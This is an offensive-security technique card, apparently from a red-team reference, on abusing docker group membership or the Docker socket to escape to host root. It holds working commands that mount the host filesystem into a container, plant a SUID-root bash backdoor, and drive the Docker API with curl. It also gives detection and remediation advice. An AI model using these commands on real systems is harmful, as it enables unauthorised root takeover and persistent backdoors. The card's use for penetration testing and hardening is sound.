---
id: PE-DOCKER-ESCAPE
title: "Docker Group / docker.sock Abuse & Container Escape to Host Root"
category: privilege-escalation
attack: ["T1611", "T1610"]
platforms: ["linux", "container"]
tags: ["docker", "container-escape", "docker-socket", "privileged-container", "host-mount"]
tools: ["docker", "curl", "deepce"]
risk: high
---
# Docker Group / docker.sock Abuse & Container Escape to Host Root

> **ATT&CK:** T1611, T1610 · **Category:** Privilege Escalation · **Platforms:** linux, container · **OPSEC risk:** high

## Overview

Membership of the local docker group, or read/write access to the Docker daemon socket (/var/run/docker.sock), is effectively equivalent to root: the user can start a container that bind-mounts the host filesystem and act as root on the host. The same escape applies from inside a container that has the socket mounted or that runs --privileged (host devices/capabilities exposed). This is one of the most common misconfiguration-driven privilege escalations on modern Linux hosts and CI runners.

## Commands

```bash
# Check whether the current user is in the 'docker' group (grants daemon control without sudo).
id
# Check for a reachable/writable Docker socket - the escape works even without docker-group membership if this is accessible (e.g. mounted into a container).
ls -la /var/run/docker.sock
# Bind-mount the host root into a container and chroot into it - you are now root on the host filesystem.
docker run -v /:/host --rm -it alpine chroot /host sh
# Plant a SUID-root shell on the host; then from a normal host session run: /tmp/rootbash -p
docker run -v /:/host --rm alpine sh -c 'cp /host/bin/bash /host/tmp/rootbash && chmod 4755 /host/tmp/rootbash'
# Drive the Docker API directly over the socket when the docker CLI is not installed (create/start a mounting container via the REST API).
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json
# Automated Docker/container enumeration and escape checks (socket, privileged flags, capabilities, mounts).
./deepce.sh
```

## Detection & OPSEC

The Docker daemon logs every container lifecycle event to journald (journalctl -u docker) and typically /var/log/syslog, including the image, bind-mount arguments (-v /:/host) and --privileged flag - these are strong, specific IOCs. 'docker ps -a' and host audit tooling show the new container; auditd can watch /var/run/docker.sock access and execve of the docker binary. Host-side file changes (a new SUID binary, edited /etc/passwd, added SSH keys) are caught by FIM. Loud: creating a container that mounts the host root or runs privileged is highly anomalous and readily alertable in container-aware EDR/runtime security (Falco rules such as 'Launch Privileged Container' or 'Container with sensitive mount').

## Remediation

Treat docker group membership as root-equivalent and restrict it to trusted administrators only; prefer rootless Docker and enable user-namespace remapping (userns-remap). Never bind-mount /var/run/docker.sock into untrusted containers, and avoid --privileged - grant only the specific capabilities needed and drop the rest (--cap-drop ALL --cap-add ...). Use read-only root filesystems, seccomp/AppArmor profiles, and stronger isolation (gVisor, Kata Containers) for multi-tenant workloads. Deploy runtime monitoring (Falco/EDR) alerting on privileged containers and sensitive host mounts, and audit docker group membership regularly.

## References

- https://attack.mitre.org/techniques/T1611/
- https://docs.docker.com/engine/security/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/index.html

